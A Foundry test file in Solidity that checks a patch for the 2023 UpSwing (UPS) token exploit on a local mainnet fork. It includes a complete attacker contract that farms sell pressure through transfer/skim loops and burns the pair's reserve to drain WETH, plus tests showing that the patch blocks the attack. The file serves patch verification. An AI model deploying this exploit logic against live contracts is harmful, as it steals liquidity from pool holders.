// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.0;

import "forge-std/Test.sol";
import "./../interface.sol";

// Patch verification for the UpSwing (UPS, Jan 2023) sellPressure / LP-burn exploit.
//
// The fix (patch/fix.diff): releasePressure() burns the redeemed pressure from the
// redeemer's own UPS balance (`_burn(_address, amount)`, taken only when the redeemer
// holds enough) instead of `_burn(UNIv2, amount)` on the live Uniswap pair. The patched
// runtime in patch/runtime/<address>.hex is the patched source (patch/src/UpSwing.sol)
// compiled with the on-chain contract's exact compiler settings; it is built by
// crypto-training's scripts/build-poc-patch.mjs and is the same code the EVM Playground
// runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2023-01-Upswing_exp --match-path test/Upswing_patch.sol -vv

interface IUPS is IERC20 {
    function myPressure(address _address) external view returns (uint256);
}

Uni_Router_V2 constant ROUTER = Uni_Router_V2(0x7a250d5630B4cF539739dF2C5dAcb4c659F2488D);
IUniswapV2Pair constant PAIR = IUniswapV2Pair(0x0e823a8569CF12C1e7C216d3B8aef64A7fC5FB34);
IUPS constant UPS = IUPS(0x35a254223960c18B69C0526c46B013D022E93902);
IERC20 constant WETH_T = IERC20(0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2);

/// The DeFiHackLabs attack from test/Upswing_exp.sol (testExploit), moved into its own
/// contract so it can run against both versions.
contract UpswingAttacker {
    uint256 public pressureFarmed;

    function run() external {
        address[] memory path = new address[](2);
        path[0] = address(WETH_T);
        path[1] = address(UPS);

        WETH_T.approve(address(ROUTER), type(uint256).max);
        ROUTER.swapExactTokensForTokens(1 ether, 0, path, address(this), block.timestamp);

        uint256 balance = UPS.balanceOf(address(this));
        for (uint256 i; i < 8; ++i) {
            UPS.transfer(address(PAIR), balance);
            PAIR.skim(address(this));
        }
        pressureFarmed = UPS.myPressure(address(this));

        UPS.transfer(address(this), 0); // fires releasePressure(address(this))

        path[0] = address(UPS);
        path[1] = address(WETH_T);
        balance = UPS.balanceOf(address(this));
        UPS.approve(address(ROUTER), type(uint256).max);
        ROUTER.swapExactTokensForTokens(balance, 0, path, address(this), block.timestamp);
    }
}

contract UpswingPatchTest is Test {
    uint256 constant SEED = 1 ether;
    string constant PATCHED_RUNTIME = "patch/runtime/0x35a254223960c18b69c0526c46b013d022e93902.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 16_433_820);
        vm.label(address(ROUTER), "uniRouterV2");
        vm.label(address(PAIR), "UPS-WETH pair");
        vm.label(address(UPS), "upsToken");
        vm.label(address(WETH_T), "weth");
    }

    function _applyPatch() internal {
        vm.etch(address(UPS), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _attack() internal returns (UpswingAttacker attacker) {
        attacker = new UpswingAttacker();
        deal(address(WETH_T), address(attacker), SEED);
        attacker.run();
    }

    /// Control: on the original code the pair's UPS reserve is burned and its WETH drained.
    function test_vulnerable_exploitDrainsPair() public {
        (uint112 ups0, uint112 weth0,) = PAIR.getReserves();
        UpswingAttacker attacker = _attack();
        (uint112 ups1, uint112 weth1,) = PAIR.getReserves();
        uint256 wethOut = WETH_T.balanceOf(address(attacker));
        emit log_named_decimal_uint("vulnerable: pressure farmed", attacker.pressureFarmed(), 18);
        emit log_named_decimal_uint("vulnerable: attacker WETH after (seed 1)", wethOut, 18);
        emit log_named_decimal_uint("vulnerable: pair WETH reserve before", weth0, 18);
        emit log_named_decimal_uint("vulnerable: pair WETH reserve after", weth1, 18);
        emit log_named_decimal_uint("vulnerable: pair UPS reserve before", ups0, 18);
        emit log_named_decimal_uint("vulnerable: pair UPS reserve after", ups1, 18);
        assertGt(wethOut, SEED + 0.3 ether, "vulnerable UpSwing should let the attacker profit");
        assertLt(weth1, weth0 / 5, "pair WETH reserve should be drained");
    }

    /// The patched token: the same attack loses money and the pair keeps its WETH.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        (, uint112 weth0,) = PAIR.getReserves();
        uint256 supplyBefore = UPS.totalSupply();
        UpswingAttacker attacker = _attack();
        (, uint112 weth1,) = PAIR.getReserves();
        uint256 wethOut = WETH_T.balanceOf(address(attacker));
        uint256 burned = supplyBefore - UPS.totalSupply();
        emit log_named_decimal_uint("patched: pressure farmed", attacker.pressureFarmed(), 18);
        emit log_named_decimal_uint("patched: UPS burned (from the attacker)", burned, 18);
        emit log_named_decimal_uint("patched: attacker WETH after (seed 1)", wethOut, 18);
        emit log_named_decimal_uint("patched: pair WETH reserve before", weth0, 18);
        emit log_named_decimal_uint("patched: pair WETH reserve after", weth1, 18);
        assertGt(attacker.pressureFarmed(), 0, "the farming loop still runs");
        assertEq(burned, attacker.pressureFarmed(), "the redemption still burns the farmed pressure");
        assertLt(wethOut, SEED, "attacker must not profit");
        // The pair only pays for UPS that is really sold into it: it ends with at least
        // its pre-attack WETH reserve (it gains the attacker's loss).
        assertGe(weth1, weth0, "pair WETH must not be drained");
    }

    /// The STEAM mechanic still works for an honest holder: a real sell into the pair
    /// accrues pressure, a zero self-transfer redeems it from the holder's own balance,
    /// and the pair's reserves are not touched by the redemption.
    function test_patched_releasePressureBurnsFromHolder() public {
        _applyPatch();
        address alice = makeAddr("alice");
        deal(address(WETH_T), alice, 1 ether);

        vm.startPrank(alice);
        address[] memory path = new address[](2);
        path[0] = address(WETH_T);
        path[1] = address(UPS);
        WETH_T.approve(address(ROUTER), type(uint256).max);
        ROUTER.swapExactTokensForTokens(1 ether, 0, path, alice, block.timestamp);

        // Sell a tenth back: the router moves the UPS to the pair, so alice accrues pressure.
        uint256 sellAmount = UPS.balanceOf(alice) / 10;
        path[0] = address(UPS);
        path[1] = address(WETH_T);
        UPS.approve(address(ROUTER), type(uint256).max);
        ROUTER.swapExactTokensForTokens(sellAmount, 0, path, alice, block.timestamp);
        uint256 pressure = UPS.myPressure(alice);
        assertGt(pressure, 0, "a real sell accrues pressure");

        (uint112 ups0, uint112 weth0,) = PAIR.getReserves();
        uint256 aliceUps = UPS.balanceOf(alice);
        uint256 supply = UPS.totalSupply();
        UPS.transfer(alice, 0); // redeem
        vm.stopPrank();

        (uint112 ups1, uint112 weth1,) = PAIR.getReserves();
        emit log_named_decimal_uint("honest: pressure redeemed", pressure, 18);
        assertEq(UPS.balanceOf(alice), aliceUps - pressure, "pressure is burned from alice");
        assertEq(UPS.totalSupply(), supply - pressure, "supply shrinks by the redeemed pressure");
        assertEq(UPS.myPressure(alice), 0, "pressure reset");
        assertEq(ups1, ups0, "pair UPS reserve untouched");
        assertEq(weth1, weth0, "pair WETH reserve untouched");
    }
}
